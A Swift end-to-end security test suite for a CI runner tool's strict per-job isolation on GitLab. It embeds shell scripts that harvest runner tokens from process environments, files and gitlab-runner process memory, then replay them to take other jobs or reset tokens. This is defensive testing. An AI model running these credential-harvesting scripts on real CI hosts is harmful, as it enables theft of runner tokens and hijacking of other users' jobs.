import E2ESupport
import Foundation
import Testing

extension Infra {
    /// `isolation: strict` on GitLab: the runner token is reset before the first stage of the job, so the token the
    /// job can still read is dead, and the host deletes the runner. `shared` is the control: there the same attack
    /// takes a second job.
    @Suite(
        "One job per runner: GitLab", .tags(.security),
        .enabled(
            if: OneJob.runtime.isAvailable && E2E.selected("KINHIN_E2E_FORGES", "gitlab")
                && (E2E.flag("KINHIN_E2E_FORGES") != nil || E2E.flag("KINHIN_E2E_HEAVY") != nil)))
    struct OneJobGitLabTests {
        private static let runtime = OneJob.runtime

        /// Tries every runner token the job can find (processes' environments and the runner's files).
        private static let attack = #"""
            TOKENS=$( { cat /proc/[0-9]*/environ 2>/dev/null | tr '\0' '\n'; grep -rahI glrt- /opt/gitlab-runner /tmp /root 2>/dev/null; } \
              | grep -aoE 'glrt-[A-Za-z0-9_.-]+' | sort -u || true )
            post() { curl -s -o /tmp/answer -w '%{http_code}' -H 'Content-Type: application/json' -d "$2" "$CI_SERVER_URL/api/v4/$1"; }
            COUNT=0; VERIFY=; REQUEST=; RESET=; STOLEN=no
            for t in $TOKENS; do
              COUNT=$((COUNT+1))
              VERIFY="$VERIFY$(post runners/verify "{\"token\":\"$t\"}"),"
              for _ in 1 2 3 4 5; do
                code=$(post jobs/request "{\"token\":\"$t\",\"info\":{\"name\":\"gitlab-runner\",\"version\":\"18.4.0\",\"executor\":\"shell\",\"features\":{}}}")
                [ "$code" = 201 ] && STOLEN=yes && break
                [ "$code" = 204 ] || break
                sleep 2
              done
              REQUEST="$REQUEST$code,"
              RESET="$RESET$(post runners/reset_authentication_token "{\"token\":\"$t\"}"),"
            done
            echo "ATTACK count=$COUNT verify=$VERIFY request=$REQUEST reset=$RESET stolen=$STOLEN end"
            """#

        private func options(_ extra: String = "", maxRunners: Int = 1) -> Lane.Options {
            var options = Lane.Options()
            options.leastPrivilege = true
            options.maxRunners = maxRunners
            options.extraConfig = "healing:\n  auto: none" + (extra.isEmpty ? "" : "\n" + extra)
            return options
        }

        @Test("run-single starts no bash before it has a job, so the token is still good while it waits")
        func idleRunnerKeepsItsToken() async throws {
            var options = options()
            options.minRunners = 1
            try await Lane.with(forge: .gitlab, runtime: Self.runtime, options: options) { lane in
                let fixture = try #require(lane.fixture as? GitLabFixture)
                let instance = try await eventually("a runner that has contacted GitLab", timeout: 600) {
                    let runners = try await fixture.projectGet("/runners?type=project_type&status=online")
                    guard let list = runners.json as? [[String: Any]], !list.isEmpty else { return String?.none }
                    return await Instances.running(Self.runtime, image: lane.image).first
                }
                // Long enough for several job polls.
                try await Task.sleep(for: .seconds(45))
                let probe = try await Self.runtime.exec(
                    instance,
                    """
                    cd /opt/gitlab-runner/*/kinhin-shell && ls
                    for p in /proc/[0-9]*; do tr '\\0' ' ' < $p/cmdline 2>/dev/null | grep -q '^/opt/gitlab-runner/gitlab-runner run-single' \\
                      && t=$(tr '\\0' '\\n' < $p/environ | sed -n 's/^CI_SERVER_TOKEN=//p'); done
                    url=$(tr '\\0' '\\n' < /proc/$(cat /opt/gitlab-runner/*/runner.pid)/cmdline | grep '^http' | head -1)
                    printf '{"token":"%s"}' "$t" | curl -s -o /dev/null -w 'verify=%{http_code}' -H 'Content-Type: application/json' -d @- "$url/api/v4/runners/verify"
                    """)
                print("[gitlab] idle runner: \(probe.replacingOccurrences(of: "\n", with: " "))")
                #expect(probe.contains("bash"), "no bash stand-in: \(probe)")
                #expect(!probe.contains("revoked"), "the stand-in ran before any job: \(probe)")
                #expect(probe.contains("verify=200"), "the waiting runner's token is not valid: \(probe)")
                #expect(await fixture.apiLog(containing: "reset_authentication_token").isEmpty)
            }
        }

        @Test("jobs finish with trace, artifacts and cache, `run:` fails closed and the host removes the runners")
        func strictJobs() async throws {
            try await Lane.with(forge: .gitlab, runtime: Self.runtime, options: options(maxRunners: 3)) { lane in
                let fixture = try #require(lane.fixture as? GitLabFixture)
                let tags = "[\(Self.runtime.jobLabels.joined(separator: ", "))]"
                try await fixture.pushPipeline(
                    """
                    full:
                      tags: \(tags)
                      script:
                        - echo "marker-full"
                        - mkdir -p out cache && echo "artifact-body" > out/a.txt && echo cached > cache/c
                      artifacts:
                        paths: [out/]
                      cache:
                        key: k
                        paths: [cache/]
                    nogit:
                      tags: \(tags)
                      variables:
                        GIT_STRATEGY: none
                        FF_CONCRETE: "true"
                        FF_SCRIPT_TO_STEP_MIGRATION: "true"
                      script:
                        - echo "marker-nogit"
                        - test ! -e .git
                    steps:
                      tags: \(tags)
                      variables:
                        FF_CONCRETE: "true"
                        FF_SCRIPT_TO_STEP_MIGRATION: "true"
                      run:
                        - name: hello
                          script: echo "marker-steps"
                    """, message: "strict jobs")

                let jobs = try await Self.finishedJobs(fixture, count: 3)
                var hosts: Set<String> = []
                for job in jobs {
                    let trace = try await fixture.projectGet("/jobs/\(job.id)/trace").text
                    print("[gitlab] job \(job.name): \(job.status)")
                    // `run:` needs the runner's step path, which would skip the stand-in: the job's own variables
                    // cannot turn it on.
                    if job.name == "steps" {
                        #expect(job.status == "failed" && trace.contains("FF_CONCRETE"), "\(trace)")
                        #expect(!trace.contains("marker-steps"), "a `run:` step ran: \(trace)")
                        continue
                    }
                    #expect(job.status == "success", "\(job.name):\n\(trace)")
                    #expect(trace.contains("marker-\(job.name)"), "\(job.name):\n\(trace)")
                    if let host = Self.host(in: trace) { hosts.insert(host) }
                    if job.name == "full" {
                        #expect(trace.contains("Uploading artifacts"), "\(trace)")
                        #expect(trace.contains("Saving cache") || trace.contains("Created cache"), "\(trace)")
                        let archive = try await fixture.projectGet("/jobs/\(job.id)/artifacts")
                        #expect(archive.status == 200 && archive.data.starts(with: Data("PK".utf8)))
                    }
                }
                #expect(hosts.count == 2, "a runner took more than one job: \(hosts)")
                try await Self.expectNoRunners(fixture)

                let resets = await fixture.apiLog(containing: "reset_authentication_token")
                let deletes = await fixture.apiLog(containing: "\"method\":\"DELETE\"").filter {
                    $0.contains("/runners/")
                }
                print("[gitlab] resets \(resets.map(Self.status)), runner deletes \(deletes.map(Self.status))")
                // The `run:` job fails before any stage, so its runner keeps its token and removes itself.
                #expect(resets.map(Self.status) == [201, 201])
                #expect(deletes.filter { Self.status($0) == 204 }.count >= 2, "\(deletes)")
                let log = lane.sandbox.log()
                #expect(!log.contains("could not retire runner"), "\(lane.logTail())")
            }
        }

        @Test("a job cannot take a second job with any runner token it can read", arguments: [true, false])
        func secondJob(strict: Bool) async throws {
            let options = options(strict ? "" : "isolation: shared", maxRunners: 2)
            try await Lane.with(forge: .gitlab, runtime: Self.runtime, options: options) { lane in
                let fixture = try #require(lane.fixture as? GitLabFixture)
                let tags = "[\(Self.runtime.jobLabels.joined(separator: ", "))]"
                let script = Self.attack.split(separator: "\n", omittingEmptySubsequences: false)
                    .map { "      \($0)" }.joined(separator: "\n")
                try await fixture.pushPipeline(
                    """
                    attack:
                      tags: \(tags)
                      script:
                        - |
                    \(script)
                    victim:
                      tags: \(tags)
                      script:
                        - echo "marker-victim on $(hostname)"
                    """, message: "attack")

                let attacked = try await Self.finishedJobs(fixture, count: 1)
                let attack = try #require(attacked.first { $0.name == "attack" }, "\(attacked)")
                let trace = try await fixture.projectGet("/jobs/\(attack.id)/trace").text
                let report = try #require(
                    trace.split(separator: "\n").last { $0.contains("ATTACK count=") }.map(String.init), "\(trace)")
                print("[gitlab \(strict ? "strict" : "shared")] \(report)")
                #expect(!report.contains("count=0 "), "the job found no token to try")
                if strict {
                    #expect(report.contains("stolen=no"), "\(report)")
                    #expect(!report.contains("200") && !report.contains("201") && !report.contains("204"), "\(report)")
                    let jobs = try await Self.finishedJobs(fixture, count: 2)
                    #expect(jobs.allSatisfy { $0.status == "success" }, "\(jobs)")
                    // GitLab forgets a job's runner once it is deleted, so compare the machines the traces name.
                    var hosts: Set<String> = []
                    for job in jobs {
                        let trace = try await fixture.projectGet("/jobs/\(job.id)/trace").text
                        hosts.insert(try #require(Self.host(in: trace), "\(trace)"))
                    }
                    #expect(hosts.count == 2, "both jobs ran on one instance: \(hosts)")
                    try await Self.expectNoRunners(fixture)
                } else {
                    #expect(report.contains("stolen=yes"), "the attack does not work even where nothing stops it")
                }
            }
        }

        /// Collects runner tokens from everything the job can reach, the runner's own memory included, and waits.
        private static let harvest = #"""
            set +e
            LOOT=$( {
              cat /proc/[0-9]*/environ /proc/[0-9]*/cmdline 2>/dev/null | tr '\0' '\n'
              grep -rahI glrt- /opt/gitlab-runner /tmp /root /var /run /etc /home 2>/dev/null
              for fd in /proc/[0-9]*/fd/*; do
                case "$(readlink "$fd" 2>/dev/null)" in *"(deleted)"*) head -c 1000000 "$fd" 2>/dev/null ;; esac
              done
              for p in /proc/[0-9]*; do
                case "$(tr '\0' ' ' < "$p/cmdline" 2>/dev/null)" in *gitlab-runner*) ;; *) continue ;; esac
                while read -r range perms _ _ _ name; do
                  case "$perms" in r*) ;; *) continue ;; esac
                  case "$name" in "[v"*) continue ;; esac
                  start=$((16#${range%-*}))
                  size=$((16#${range#*-} - start))
                  [ "$size" -le 268435456 ] || continue
                  dd if="$p/mem" bs=1M iflag=skip_bytes,count_bytes skip="$start" count="$size" status=none 2>/dev/null
                done < "$p/maps"
              done
            } | grep -aoE 'glrt-[A-Za-z0-9_.-]+' | sort -u | tr '\n' ' ' )
            echo "LOOT $(printf %s "$LOOT" | base64 -w0) END"
            sleep 90
            """#

        @Test("a runner token the job copies out takes nothing from a second client", arguments: [true, false])
        func replayedToken(strict: Bool) async throws {
            let options = options(strict ? "" : "isolation: shared")
            try await Lane.with(forge: .gitlab, runtime: Self.runtime, options: options) { lane in
                let fixture = try #require(lane.fixture as? GitLabFixture)
                let tags = "[\(Self.runtime.jobLabels.joined(separator: ", "))]"
                let script = Self.harvest.split(separator: "\n", omittingEmptySubsequences: false)
                    .map { "      \($0)" }.joined(separator: "\n")
                try await fixture.pushPipeline(
                    """
                    thief:
                      tags: \(tags)
                      script:
                        - |
                    \(script)
                    victim:
                      tags: \(tags)
                      script:
                        - echo "marker-victim on $(hostname)"
                    """, message: "replay")

                let (thief, encoded) = try await eventually("the job to print its loot", timeout: 900, interval: 3) {
                    for job in try await Self.jobs(fixture) where job.name == "thief" {
                        let trace = try await fixture.projectGet("/jobs/\(job.id)/trace").text
                        let words = trace.split(whereSeparator: \.isWhitespace).map(String.init)
                        if let at = words.lastIndex(of: "LOOT"), at + 2 < words.count, words[at + 2].hasPrefix("END") {
                            return (job, words[at + 1])
                        }
                    }
                    return (Job, String)?.none
                }
                let loot = Data(base64Encoded: encoded).map { String(decoding: $0, as: UTF8.self) } ?? ""
                let tokens = loot.split(separator: " ").map(String.init)
                #expect(!tokens.isEmpty, "the job found no token to replay")

                let during = try await Self.replay(tokens, fixture: fixture)
                print("[gitlab \(strict ? "strict" : "shared")] \(tokens.count) token(s), during the job: \(during)")
                if strict {
                    #expect(during.verified == 0 && during.stolen == 0, "a copied token works during its job")
                } else {
                    #expect(during.verified > 0 && during.stolen > 0, "the replay fails even where nothing stops it")
                }

                _ = try await eventually("the thief to finish", timeout: 300, interval: 5) {
                    try await Self.jobs(fixture).contains { $0.id == thief.id && $0.status == "success" } ? true : nil
                }
                try await Task.sleep(for: .seconds(30))
                await lane.daemon?.stop()
                let after = try await Self.replay(tokens, fixture: fixture)
                print("[gitlab \(strict ? "strict" : "shared")] after the job: \(after)")
                #expect(after.verified == 0 && after.stolen == 0, "a copied token outlives its job")
            }
        }

        private static func replay(_ tokens: [String], fixture: GitLabFixture) async throws -> (
            verified: Int, stolen: Int, answers: [String]
        ) {
            var verified = 0
            var stolen = 0
            var answers: [String] = []
            for token in tokens {
                let verify = try await fixture.runnerCall("runners/verify", token: token)
                if verify.status == 200 { verified += 1 }
                var request = try await fixture.runnerCall("jobs/request", token: token)
                // A 204 can be a queue that has not caught up: ask again a few times.
                for _ in 0..<4 where request.status == 204 {
                    try await Task.sleep(for: .seconds(2))
                    request = try await fixture.runnerCall("jobs/request", token: token)
                }
                if request.status == 201 { stolen += 1 }
                answers.append("verify=\(verify.status) request=\(request.status)")
            }
            return (verified, stolen, answers)
        }

        // MARK: - GitLab's side

        private struct Job: Sendable {
            let id: Int
            let name: String
            let status: String
        }

        private static func jobs(_ fixture: GitLabFixture) async throws -> [Job] {
            let response = try await fixture.projectGet("/jobs?per_page=100")
            return ((response.json as? [[String: Any]]) ?? []).compactMap { job in
                guard let id = job["id"] as? Int, let name = job["name"] as? String,
                    let status = job["status"] as? String
                else { return nil }
                return Job(id: id, name: name, status: status)
            }
        }

        /// The machine the runner says it ran the job on.
        private static func host(in trace: String) -> String? {
            guard let at = trace.range(of: "Running on ") else { return nil }
            return trace[at.upperBound...].split(whereSeparator: { $0 == " " || $0.isNewline }).first.map(String.init)
        }

        private static func finishedJobs(_ fixture: GitLabFixture, count: Int) async throws -> [Job] {
            try await eventually("\(count) finished job(s)", timeout: 900, interval: 5) {
                let done = try await jobs(fixture).filter { ["success", "failed", "canceled"].contains($0.status) }
                return done.count >= count ? done : nil
            }
        }

        private static func expectNoRunners(_ fixture: GitLabFixture) async throws {
            try await eventually("GitLab to list no runner", timeout: 180, interval: 5) {
                let response = try await fixture.projectGet("/runners?type=project_type")
                guard let list = response.json as? [[String: Any]] else { return Bool?.none }
                return list.isEmpty ? true : nil
            }
        }

        private static func status(_ line: String) -> Int {
            let object = try? JSONSerialization.jsonObject(with: Data(line.utf8)) as? [String: Any]
            return object?["status"] as? Int ?? 0
        }
    }
}
